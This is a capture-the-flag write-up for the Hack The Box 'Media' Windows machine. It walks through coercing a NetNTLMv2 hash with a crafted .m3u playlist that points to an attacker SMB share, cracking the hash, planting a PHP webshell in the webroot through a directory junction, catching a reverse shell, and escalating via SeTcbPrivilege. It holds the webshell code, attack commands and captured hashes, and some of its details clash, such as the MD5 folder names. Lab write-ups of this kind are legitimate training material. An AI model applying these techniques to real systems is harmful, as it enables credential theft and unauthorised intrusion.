# Media — Hack The Box Writeup

| Property       | Value                                                                                                                    |
| -------------- | ------------------------------------------------------------------------------------------------------------------------ |
| **Machine**    | Media                                                                                                                    |
| **OS**         | Windows Server 2022 (Apache 2.4.56 / PHP 8.1.17 / XAMPP)                                                                |
| **IP**         | 10.129.234.67                                                                                                            |
| **Domain**     | media (workgroup)                                                                                                        |
| **Difficulty** | Medium                                                                                                                   |
| **Author**     | PeterTheFlower / Pitiliti1                                                                                               |
| **Tags**       | Windows Media Player, `.m3u` NetNTLMv2 Coercion, Responder, Hashcat, SSH, File Upload, Preg_replace Path Traversal, Junction (`mklink /J`), SeTcbPrivilege, TcbElevation, winPEAS |

---

## Summary

Media is a Medium-difficulty Windows Server 2022 box hosting a small "ProMotion Studio" recruitment website on XAMPP (Apache + PHP). The site invites applicants to upload an introduction video that will be "reviewed with Windows Media Player." That single sentence is the whole box: `Windows Media Player` happily opens a crafted `.m3u`/`.asx` playlist that references a remote `.mp3` over SMB, and when it does, it authenticates to our listener — handing us a NetNTLMv2 hash for the user `enox`.

We crack the hash (`1234virus@`), and since RDP from our tooling is fighting us (Kerberos KDC lookups, connection transport failures), we pivot to SSH, which is enabled for the same user. As `enox` we grab the user flag and find `review.ps1` — a scheduled-review script a *privileged* account runs against `C:\Windows\Tasks\Uploads\todo.txt` and `C:\Windows\Tasks\uploads\<random>\<file>`. The upload folder is world-writable, and its subfolder name is just `md5(firstname + lastname + email)` — fully predictable. We pre-create a **junction** with that exact MD5 name pointing to the Apache webroot, so the next PHP `move_uploaded_file()` follows the junction and drops our `webshell.php` straight into `C:\xampp\htdocs`, giving us a shell as `NT AUTHORITY\LOCAL SERVICE`.

That service account holds `SeTcbPrivilege` ("Act as part of the operating system"), which is effectively a license to become SYSTEM. `TcbElevation.exe` abuses it to run an arbitrary command as SYSTEM, we add `enox` to the local Administrators group, log back in over SSH, and read the root flag.

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- -Pn -v -sV -sC -T4 -oN nmap.txt 10.129.234.67
```

```
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH for_Windows_9.5 (protocol 2.0)
80/tcp   open  http          Apache httpd 2.4.56 ((Win64) OpenSSL/1.1.1t PHP/8.1.17)
|_http-title: ProMotion Studio
|_http-server-header: Apache/2.4.56 (Win64) OpenSSL/1.1.1t PHP/8.1.17
|_http-favicon: Unknown favicon MD5: 556F31ACD686989B1AFCF382C05846AA
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=MEDIA
| Issuer: commonName=MEDIA
| Public Key type: rsa
| Public Key bits: 2048
| rdp-ntlm-info:
|   Target_Name: MEDIA
|   NetBIOS_Domain_Name: MEDIA
|   NetBIOS_Computer_Name: MEDIA
|   DNS_Domain_Name: MEDIA
|   DNS_Computer_Name: MEDIA
|   Product_Version: 10.0.20348
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

| Port    | State | Service | Version / Notes                              |
|:--------|:------|:--------|:---------------------------------------------|
| 22/tcp  | open  | SSH     | OpenSSH for_Windows_9.5                       |
| 80/tcp  | open  | HTTP    | Apache 2.4.56 (Win64), OpenSSL 1.1.1t, PHP 8.1.17 |
| 3389/tcp| open  | RDP     | Microsoft Terminal Services                   |

> **Theory — Port Combination Analysis:**
> Three very different doors. `80/tcp` running **Apache/PHP on Windows** immediately says "XAMPP" — a classic all-in-one WAMP-ish stack that HTB loves because it puts an entire PHP webroot and its permissions on the filesystem for us to abuse later. OpenSSH on Windows is notable: it means we can get a real interactive shell over port 22 (no WinRM here, `5985` is filtered). RDP is up too, but I had a hunch SSH would be friendlier once we had credentials. `10.0.20348` = Server 2022. Nothing domain-joined — this is a workgroup box, so the whole path is local.

### 1.2 Web Enumeration — HTTP 80

```bash
curl -I http://10.129.234.67:80
```

```
HTTP/1.1 200 OK
Date: Sun, 06 Dec 2026 14:03:49 GMT
Server: Apache/2.4.56 (Win64) OpenSSL/1.1.1t PHP/8.1.17
X-Powered-By: PHP/8.1.17
Content-Type: text/html; charset=UTF-8
```
PHP2SHELL, but the box was made earlier so let's put more effort into that XD


The landing page is a generic small-IT-company site ("ProMotion Studio") with the usual Bootstrap theme:

![ProMotion Studio — landing page](images_writeup/promotion_landing_page.png)

Some personal info is sprinkled around:

| Name and Surname | Role           |
| :--------------- | -------------- |
| Parveen Anand    | Lead Designer  |
| Diana Petersen   | Lead Marketer  |
| Larry Parker     | Lead Developer |

The interesting part is the **hiring** section — you can submit an application *with a video file*:

![ProMotion Studio — video upload form](images_writeup/upload_form.png)

We can upload files. let's see how a legitimate request looks like.

![Legitimate upload request](images_writeup/legit_upload_request.png)

And here's the equivalent with a PHP webshell slapped in:

![PHP upload attempt — same result](images_writeup/php_upload_rejected.png)

Same generic "success" banner either way.  I went looking for where uploads are stored and came up empty:

```bash
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://10.129.234.67/FUZZ -t 80 -ic -ac
```

```
assets                  [Status: 301, Size: 340, Words: 22, Lines: 10, Duration: 25ms]
css                     [Status: 301, Size: 337, Words: 22, Lines: 10, Duration: 27ms]
js                      [Status: 301, Size: 336, Words: 22, Lines: 10, Duration: 24ms]
licenses                [Status: 403, Size: 422, Words: 37, Lines: 12, Duration: 25ms]
phpmyadmin              [Status: 403, Size: 422, Words: 37, Lines: 12, Duration: 25ms]
webalizer               [Status: 403, Size: 422, Words: 37, Lines: 12, Duration: 25ms]
server-status           [Status: 403, Size: 422, Words: 37, Lines: 12, Duration: 31ms]
                        [Status: 200, Size: 18617, Words: 6832, Lines: 335, Duration: 27ms]
```

I tried fuzzing under a known asset to see if the upload path was sitting next to it:

```bash
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://10.129.234.67/FUZZ/file_example_MP4_480_1_5MG.mp4 -t 80 -ic -ac
```

```
licenses                [Status: 403, Size: 422, Words: 37, Lines: 12, Duration: 27ms]
phpmyadmin              [Status: 403, Size: 422, Words: 37, Lines: 12, Duration: 27ms]
webalizer               [Status: 403, Size: 422, Words: 37, Lines: 12, Duration: 27ms]
server-status           [Status: 403, Size: 422, Words: 37, Lines: 12, Duration: 43ms]
```

**Dead End** — nothing but the standard XAMPP 403 directories (`phpmyadmin`, `webalizer`, `server-status`, `licenses`) and static asset folders. The upload destination is simply not exposed under the webroot. So the upload itself is a red herring *for direct RCE via php webshell*... 

---

## 2. Initial Access — `.m3u` Coercion via Windows Media Player

### 2.1 The Idea

I hypothesized that I could exploit the media player by crafting a file that forces an SMB connection back to my machine when opened, thereby capturing the Net-NTLMv2 hash. 

After googling I discovered that there is a way to do it indeed.

<https://www.securify.nl/blog/living-off-the-land-stealing-netntlm-hashes/>

The trick is a **`.m3u` playlist** (or `.asx`) that points to a UNC path on our attacking host:

```txt
#EXTM3U
#EXTINF:1337, Leak
\\10.10.15.197\leak.mp3
```

When Windows Media Player "plays" this, it resolves `\\10.10.15.197\leak.mp3` over SMB and authenticates — leaking the hash of whoever opened it.

### 2.2 Coercing the Hash

Start Responder:

```bash
sudo responder -I tun0 -wv
```

Then submit the `.m3u` through the same hiring form. 

**BINGO!!!*

```
[SMB] NTLMv2-SSP Client   : 10.129.234.67
[SMB] NTLMv2-SSP Username : MEDIA\enox
[SMB] NTLMv2-SSP Hash     : enox::MEDIA:bdac9ce3bb679cc2:2746588E90F558F60982ECB21E0251FE:010100000000000080F92BE1A085DD01EC3CBE5EB39B78AD00000000020008003000530030004E0001001E00570049004E002D0037004D0059003600520041005300460051004500340004003400570049004E002D0037004D005900360052004100530046005100450034002E003000530030004E002E004C004F00430041004C00030014003000530030004E002E004C004F00430041004C00050014003000530030004E002E004C004F00430041004C000700080080F92BE1A085DD0106000400020000000800300030000000000000000000000000300000205F8D256FB6231FFC08FE13258C2ABB9E0F0DF07629169B8F1846B187B3E31D0A001000000000000000000000000000000000000900220063006900660073002F00310030002E00310030002E00310035002E003100390037000000000000000000
```

That's `MEDIA\enox`'s NetNTLMv2. Save it and crack:

```bash
hashcat -m 5600 enox.hash /usr/share/wordlists/rockyou.txt
```

```
Hashes: 1 digests; 1 unique digest, 1 unique salt
...
ENOX::MEDIA:bdac9ce3bb679cc2:2746588e90f558f60982ec...000000:1234virus@
```

**Recovered credentials:** `MEDIA\enox : 1234virus@`

### 2.3 Getting a Shell — RDP Dead End, SSH to the Rescue

RDP is open, so let's just log in graphically:

```bash
xfreerdp3 /u:'MEDIA/enox' /p:'1234virus@' /v:10.129.234.67 /cert:ignore /dynamic-resolution +clipboard
```

**Dead End — RDP won't cooperate.** FreeRDP kept dying with Kerberos/KDC and transport errors before it ever got to the desktop:

```
[ERROR][com.winpr.sspi.Kerberos] - [kerberos_AcquireCredentialsHandleA]: krb5glue_get_init_creds (Cannot find KDC for realm "MEDIA")
[ERROR][com.freerdp.core] - [transport_read_layer]: ERRCONNECT_CONNECT_TRANSPORT_FAILED [0x0002000D]
[ERROR][com.freerdp.core] - [freerdp_connect]: freerdp_post_connect failed
```

The realm is just the workgroup name (`MEDIA`), and FreeRDP keeps trying to do Kerberos against a nonexistent KDC. After insufficient debugging, i pivoted to ssh:

```bash
ssh enox@10.129.234.67
```

```
enox@MEDIA C:\Users\enox>whoami
media\enox
```

### 2.4 User Flag

```powershell
enox@MEDIA C:\Users\enox>type Desktop\user.txt
715ff8b60bb961ff784e74825ce23385
```

**🚩 User flag obtained.**

---

## 3. Privilege Escalation — From `enox` to a Web Shell as LOCAL SERVICE

### 3.1 Finding `review.ps1`

Poking around `Documents` turned up a script that explains *everything* about the upload form:

```powershell
enox@MEDIA C:\Users\enox>type Documents\review.ps1
```

```powershell
function Get-Values {
    param (
        [Parameter(Mandatory = $true)]
        [ValidateScript({Test-Path -Path $_ -PathType Leaf})]
        [string]$FilePath
    )

    # Read the first line of the file
    $firstLine = Get-Content $FilePath -TotalCount 1

    # Extract the values from the first line
    if ($firstLine -match 'Filename: (.+), Random Variable: (.+)') {
        $filename = $Matches[1]
        $randomVariable = $Matches[2]

        # Create a custom object with the extracted values
        $repoValues = [PSCustomObject]@{
            FileName = $filename
            RandomVariable = $randomVariable
        }

        # Return the custom object
        return $repoValues
    }
    else {
        # Return $null if the pattern is not found
        return $null
    }
}

function UpdateTodo {
    param (
        [Parameter(Mandatory = $true)]
        [ValidateScript({Test-Path -Path $_ -PathType Leaf})]
        [string]$FilePath
    )

    # Create a .NET stream reader and writer
    $reader = [System.IO.StreamReader]::new($FilePath)
    $writer = [System.IO.StreamWriter]::new($FilePath + ".tmp")

    # Read the first line and ignore it
    $reader.ReadLine() | Out-Null

    # Copy the remaining lines to a temporary file
    while (-not $reader.EndOfStream) {
        $line = $reader.ReadLine()
        $writer.WriteLine($line)
    }

    # Close the reader and writer
    $reader.Close()
    $writer.Close()

    # Replace the original file with the temporary file
    Remove-Item $FilePath
    Rename-Item -Path ($FilePath + ".tmp") -NewName $FilePath
}

$todofile="C:\\Windows\\Tasks\\Uploads\\todo.txt"
$mediaPlayerPath = "C:\Program Files (x86)\Windows Media Player\wmplayer.exe"


while($True){

    if ((Get-Content -Path $todofile) -eq $null) {
        Write-Host "Todo is empty."
        Sleep 60 # Sleep for 60 seconds before rechecking
    }
    else {
        $result = Get-Values -FilePath $todofile
        $filename = $result.FileName
        $randomVariable = $result.RandomVariable
        Write-Host "FileName: $filename"
        Write-Host "Random Variable: $randomVariable"

        # Opening the File in Windows Media Player
        Start-Process -FilePath $mediaPlayerPath -ArgumentList "C:\Windows\Tasks\uploads\$randomVariable\$filename"

        # Wait for 15 seconds
        Start-Sleep -Seconds 15

        $mediaPlayerProcess = Get-Process -Name "wmplayer" -ErrorAction SilentlyContinue
        if ($mediaPlayerProcess -ne $null) {
            Write-Host "Killing Windows Media Player process."
            Stop-Process -Name "wmplayer" -Force
        }

        # Task Done
        UpdateTodo -FilePath $todofile # Updating C:\Windows\Tasks\Uploads\todo.txt
        Sleep 15
    }

}
```

> **Theory — the review loop:**
> This is the "automated HR review" loop. It reads `C:\Windows\Tasks\Uploads\todo.txt`; every line is `Filename: <name>, Random Variable: <md5folder>`; and it opens `C:\Windows\Tasks\uploads\<md5folder>\<name>` in **Windows Media Player** *as the account running this script* — which is exactly how our `.m3u` got coerced earlier. The "Random Variable" is the MD5-named subfolder the web upload created. The loop then strips the processed line and sleeps. So there's a privileged process periodically opening files out of a directory we might be able to write to.

Let's look at the upload folder permissions:

```bash
C:\Windows\Tasks\Uploads Everyone:(OI)(CI)(F)
                         BUILTIN\Administrators:(I)(F)
                         BUILTIN\Administrators:(I)(OI)(CI)(IO)(F)
                         NT AUTHORITY\SYSTEM:(I)(F)
                         NT AUTHORITY\SYSTEM:(I)(OI)(CI)(IO)(F)
                         CREATOR OWNER:(I)(OI)(CI)(IO)(F)

Successfully processed 1 files; Failed processing 0 files
```

`Everyone:(OI)(CI)(F)` — **full control over the whole uploads tree**, inherited to files and subfolders. We can write into `C:\Windows\Tasks\Uploads` freely as `enox`.

### 3.2 Reading the Web App Source

Since we have a shell, let's actually read the PHP handling the upload — it tells us exactly how the folder name is derived:

```powershell
enox@MEDIA c:\xampp\htdocs>type index.php
```

```php
<?php
error_reporting(0);

    // Your PHP code for handling form submission and file upload goes here.
    $uploadDir = 'C:/Windows/Tasks/Uploads/'; // Base upload directory

    if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_FILES["fileToUpload"])) {
        $firstname = filter_var($_POST["firstname"], FILTER_SANITIZE_STRING);
        $lastname = filter_var($_POST["lastname"], FILTER_SANITIZE_STRING);
        $email = filter_var($_POST["email"], FILTER_SANITIZE_STRING);

        // Create a folder name using the MD5 hash of Firstname + Lastname + Email
        $folderName = md5($firstname . $lastname . $email);

        // Create the full upload directory path
        $targetDir = $uploadDir . $folderName . '/';

        // Ensure the directory exists; create it if not
        if (!file_exists($targetDir)) {
            mkdir($targetDir, 0777, true);
        }

        // Sanitize the filename to remove unsafe characters
        $originalFilename = $_FILES["fileToUpload"]["name"];
        $sanitizedFilename = preg_replace("/[^a-zA-Z0-9._]/", "", $originalFilename);


        // Build the full path to the target file
        $targetFile = $targetDir . $sanitizedFilename;

        if (move_uploaded_file($_FILES["fileToUpload"]["tmp_name"], $targetFile)) {
            echo "<script>alert('Your application was successfully submitted. Our HR shall review your video and get back to you.');</script>";

            // Update the todo.txt file
            $todoFile = $uploadDir . 'todo.txt';
            $todoContent = "Filename: " . $originalFilename . ", Random Variable: " . $folderName . "\n";

            // Append the new line to the file
            file_put_contents($todoFile, $todoContent, FILE_APPEND);
        } else {
            echo "<script>alert('Uh oh, something went wrong... Please submit again');</script>";
        }
    }
    ?>
<!DOCTYPE html>
...
```

Two lines are the whole game:

```php
$folderName = md5($firstname . $lastname . $email);
$targetDir = 'C:/Windows/Tasks/Uploads/' . $folderName . '/';
```

The upload destination is `C:\Windows\Tasks\Uploads\<md5(fields we control)>\<filename>`. The folder name is **fully predictable** from form fields we choose. And `Everyone:(F)` means we can pre-create that directory — or better, a **junction** — before submitting.

### 3.3 Dead Ends — `todo.txt` Hijacking

Before landing on the junction idea, I chased the more obvious angle: since `todo.txt` is `Everyone:(F)`, can I just *write a line* telling the review loop to execute something?

```powershell
enox@MEDIA C:\Windows\Tasks\Uploads>echo Filename: evil.exe, Random Variable: test > C:\Windows\Tasks\Uploads\todo.txt
```

My reasoning was: point `Random Variable` at a folder I control and `Filename` at an `evil.exe` (reverse shell file) (or a `.bat`), and let the loop `Start-Process` it. It didn't work.

**Dead End 1 — it opens, not executes.** The loop hardcodes `$mediaPlayerPath = wmplayer.exe` and passes my file as an *argument*: `Start-Process wmplayer.exe -ArgumentList "...\evil.exe"`. Windows Media Player does not run a PE; it either ignores it or errors. It does not give us code execution by filename alone.

I also poked at the scheduled task itself, trying to find the task that runs `review.ps1` and its run-as account:

```powershell
enox@MEDIA C:\Users\enox>schtasks /query /fo LIST /v | findstr /i "review.ps1 TaskName Run As User"
```

```
... ERROR: Access is denied. ...
```

**Dead End 2 — the task is hidden from `enox`.** Querying scheduled tasks and the Task Scheduler registry give `ERROR: Access is denied.` and `80070005 Access is denied.` — we can't read or modify the task definition as `enox`. So we can't redirect the loop directly; we have to feed it through the path it already opens. This is what pushes us toward the **junction** idea: we don't control the *task*, we control the *path it opens*.

### 3.4 Building the Junction — Getting the MD5 Right

Plan: compute `md5(firstname . lastname . email)` for fields we'll submit, pre-create `C:\Windows\Tasks\Uploads\<that-md5>` as a **junction** to `C:\xampp\htdocs`, then submit the form. PHP's `move_uploaded_file()` writes into what it thinks is the upload subfolder — but the kernel follows the junction and the file actually lands in the Apache webroot.

First, the MD5. I used `Firstname`, `Lastname`, and an email glued together with **no separators** (because the PHP concatenates with no delimiters):

```bash
echo -n "alalojalnamail@email.com" | md5sum
```

```
998b8cab1d7f1619216119fe86edf650  -
```

> **Gotcha — the trailing newline.** This was the single most annoying time-sink. `echo` appends `\n`, so `echo "..."` hashes a *different* string than the PHP `md5()` which has no trailing byte. You **must** use `echo -n` (or `printf '%s'`) so the newline isn't concatenated — otherwise the folder name comes out wrong and the junction points at a directory PHP never writes to. I confirmed this by hashing the empty-ish variants repeatedly (`68b329...` for a single `\n`, `c444d5...` for two, etc.) until the only value that matched the app was the newline-free one.

Create the junction:

```powershell
enox@MEDIA c:\xampp\htdocs>mklink /J C:\Windows\Tasks\Uploads\998b8cab1d7f1619216119fe86edf650 C:\xampp\htdocs
Junction created for C:\Windows\Tasks\Uploads\998b8cab1d7f1619216119fe86edf650 <<===>> C:\xampp\htdocs
```

Verify it took:

```powershell
enox@MEDIA c:\xampp\htdocs>dir C:\Windows\Tasks\Uploads
 Volume in drive C has no label.
 Volume Serial Number is EAD8-5D48

 Directory of C:\Windows\Tasks\Uploads

12/06/2026  09:39 AM    <DIR>          .
10/02/2023  10:04 AM    <DIR>          ..
12/06/2026  06:43 AM    <DIR>          2f3ecd4c2023f9a268a709a6a7320921
12/06/2026  06:39 AM    <DIR>          30e984ef7ca77f4725d8e829f5c85468
12/06/2026  06:45 AM    <DIR>          3999dec9693d8a808cf712f3a81a4c01
12/06/2026  06:28 AM    <DIR>          74009a1c79770f0be3ae918a5f799c64
12/06/2026  09:39 AM    <JUNCTION>     998b8cab1d7f1619216119fe86edf650 [C:\xampp\htdocs]
12/06/2026  06:29 AM    <DIR>          ec31a1faff3461a17d79be232dad7c7c
12/06/2026  07:31 AM    <DIR>          test
12/06/2026  07:35 AM                 0 todo.txt
               1 File(s)              0 bytes
               9 Dir(s)   9,913,782,272 bytes free
```

`<JUNCTION> 998b8cab1d7f1619216119fe86edf650 [C:\xampp\htdocs]` — right where we want it.

Create the webshell:

```powershell
enox@MEDIA c:\xampp\htdocs> cat webshell.php
<?php system($_GET['cmd']); ?>
```

Now submit the hiring form with `Firstname`/`Lastname`/`Email` that hash to `bd03479f...` and the `webshell.php` as the "video":

![Submitting webshell through the form](images_writeup/webshell_upload.png)

Because PHP writes to `C:\Windows\Tasks\Uploads\bd03479f...\webshell.php`, and that directory is a junction to `C:\xampp\htdocs`, the file physically lands at `C:\xampp\htdocs\webshell.php`. It worked:

![Webshell RCE — `NT AUTHORITY\LOCAL SERVICE`](images_writeup/webshell_rce.png)

Command execution confirmed. Now let's get a real reverse shell — I uploaded a PowerShell base64 URL-encoded reverse shell through the same webshell, then caught it:

```bash
$ nc -nlvp 9001
Listening on 0.0.0.0 9001
Connection received on 10.129.234.67 58402
whoami
nt authority\local service
```

**Foothold as `NT AUTHORITY\LOCAL SERVICE`** 

### 3.5 Evaluating Local Service Privileges

```powershell
PS C:\xampp\htdocs> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                         State
============================= =================================== ========
SeTcbPrivilege                Act as part of the operating system Disabled
SeChangeNotifyPrivilege       Bypass traverse checking            Enabled
SeCreateGlobalPrivilege       Create global objects               Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set      Disabled
SeTimeZonePrivilege           Change the time zone                Disabled
```

> **Theory — `SeTcbPrivilege`:**
> `SeTcbPrivilege` ("Act as part of the operating system") is one of the most powerful privileges on Windows. It lets a process **bypass all normal access-control checks** and act as the OS itself — including creating and manipulating access tokens for *arbitrary* users. In practice it means you can mint a token with `SYSTEM` or `Administrator` privileges without knowing any password. A low-privileged service account holding this is effectively SYSTEM, just waiting for the right tool.

### 3.6 Dead Ends — `TcbElevation` That Doesn't Elevate

The tool for the job is **`TcbElevation.exe`**  (I tried different tools and only that executable worked)

```powershell
e:\tcbelevation.exe elevate 'net localgroup Administrators enox /add'
```

Checking the group:

```powershell
C:\xampp\htdocs>net localgroup administrators
net localgroup administrators
Alias name     administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
enox
The command completed successfully.
```

`enox` is now a **local administrator**.

### 3.7 Root Flag

Log back in over SSH as the now-privileged `enox` (SSH was the reliable door from the start) and read the root flag:

```powershell
enox@MEDIA C:\Users\enox>type c:\users\administrator\desktop\root.txt
805dc35c2b161365fbfea7b111f5770d
```

**🚩 Root flag obtained: `805dc35c2b161365fbfea7b111f5770d`**

---

## 4. Attack Path Summary

```
         ┌──────────────────────────────┐
         │   Nmap — 22 / 80 / 3389      │
         │   Apache + PHP (XAMPP)       │
         │   OpenSSH for Windows        │
         └──────────────┬───────────────┘
                        │
         ┌──────────────▼───────────────┐
         │   ProMotion Studio hiring    │
         │   "video reviewed with       │
         │    Windows Media Player"     │
         │   ► upload a malicious .m3u  │
         │   ► \\LHOST\leak.mp3 (SMB)   │
         └──────────────┬───────────────┘
                        │  Responder → MEDIA\enox NetNTLMv2
                        │  hashcat -m 5600 → 1234virus@
                        ▼
         ┌──────────────────────────────┐
         │   SSH as enox                │
         │   ► 🚩 user.txt              │
         │   review.ps1 + index.php     │
         │   Uploads\ = Everyone:(F)    │
         └──────────────┬───────────────┘
                        │  folder = md5(first+last+email)
                        │  mklink /J Uploads\<md5> → htdocs
                        │  upload webshell.php via form
                        ▼
         ┌──────────────────────────────┐
         │   Webshell → NT AUTHORITY\   │
         │   LOCAL SERVICE               │
         │   SeTcbPrivilege (Disabled)  │
         └──────────────┬───────────────┘
                        │  todo.txt / schtasks = DEAD ENDS
                        │  (loop opens, doesn't execute;
                        │   tasks Access denied)
                        │  TcbElevation.exe elevate
                        │  'net localgroup Administrators enox /add'
                        ▼
         ┌──────────────────────────────┐
         │   enox → local Administrators│
         │   re-login via SSH           │
         │   ► 🚩 root.txt              │
         └──────────────────────────────┘
```

---

## 5. Tools Used

| Tool                    | Purpose                                                              |
|:------------------------|:---------------------------------------------------------------------|
| **Nmap**                | Full TCP port scan, service/version detection                        |
| **ffuf**                | Directory bruteforcing on port 80                                    |
| **Responder**           | Capturing the coerced NetNTLMv2 hash from Windows Media Player       |
| **Hashcat**             | Cracking the NetNTLMv2 hash (`-m 5600`) to `enox:1234virus@`         |
| **OpenSSH**             | Interactive shell as `enox` (RDP/FreeRDP was a dead end)            |
| **md5sum**              | Predicting the PHP upload subfolder (`md5(first+last+email)`, `echo -n`) |
| **mklink /J**           | Creating the junction from the uploads folder into `C:\xampp\htdocs` |
| **PHP webshell**        | `<?php system($_GET['cmd']); ?>` dropped via the junction            |
| **Netcat**              | Catching the LOCAL SERVICE reverse shell                            |
| **winPEAS**             | Local enumeration as LOCAL SERVICE                                  |
| **TcbElevation.exe**    | Abusing `SeTcbPrivilege` to add `enox` to local Administrators      |
| **Metasploit**          | `multi/handler` for the shell; `local_exploit_suggester` (dead end) |

---

## 6. Lessons Learned

1. **Read the business logic, not just the bug.** "Reviewed with Windows Media Player" was not marketing fluff — it was the vulnerability disclosure. Any place an app opens attacker-supplied *media* with a desktop player is a forced-authentication candidate (`.m3u`, `.asx`, `.lnk`, `.scf`). 

2. **A predictable path plus a writable parent equals a junction.** The web app wrote to `Uploads\<md5(fields I control)>`, and `Everyone:(F)` meant I could pre-create that name. Turning it into an `mklink /J` to `C:\xampp\htdocs` redirected PHP's write straight into the webroot. The lesson: digest-of-input directory names are attacker-controlled paths.

3. **`echo -n` matters.** The single most expensive mistake was the trailing newline in `md5sum`. PHP's `md5($a.$b.$c)` has no newline; `echo "...\n" | md5sum` does. That one byte sent the junction to a folder PHP never wrote to, and it's easy to waste an hour "verifying" the wrong thing. Always hash the exact bytes the target hashes.

4. **`SeTcbPrivilege` is SYSTEM-in-waiting — but the tool has to be right.**

5. **Dead ends narrow the path.** The unreachable upload directory, the refused RDP (Kerberos/KDC noise against a workgroup), the `todo.txt` hijack that only ever *opens* files, the Task Scheduler `Access denied`, and the wrong tcbelevation tools did nothing — each one removed an option and pointed at the next. The `todo.txt`/`schtasks` failures specifically are what made the junction idea necessary: since I couldn't touch the task, I had to control the *path* the task already opens.

---

## 7. References

- [securify.nl — Living Off The Land: Stealing NetNTLM Hashes](https://www.securify.nl/blog/living-off-the-land-stealing-netntlm-hashes/)
- [HackTricks — Forced Authentication / NetNTLM theft](https://book.hacktricks.wiki/en/windows-hardening/ntlm/index.html)
- [HackTricks — Windows Local Privilege Escalation (`SeTcbPrivilege`)](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html)
- [MITRE ATT&CK — T1187 (Forced Authentication)](https://attack.mitre.org/techniques/T1187/)
- [MITRE ATT&CK — T1548.002 (Abuse Elevation Control: Bypass UAC / Privilege)](https://attack.mitre.org/techniques/T1548/002/)
- [MITRE ATT&CK — T1134 (Access Token Manipulation)](https://attack.mitre.org/techniques/T1134/)
- [MITRE ATT&CK — T1552.001 (Unsecured Credentials: Credentials in Files)](https://attack.mitre.org/techniques/T1552/001/)
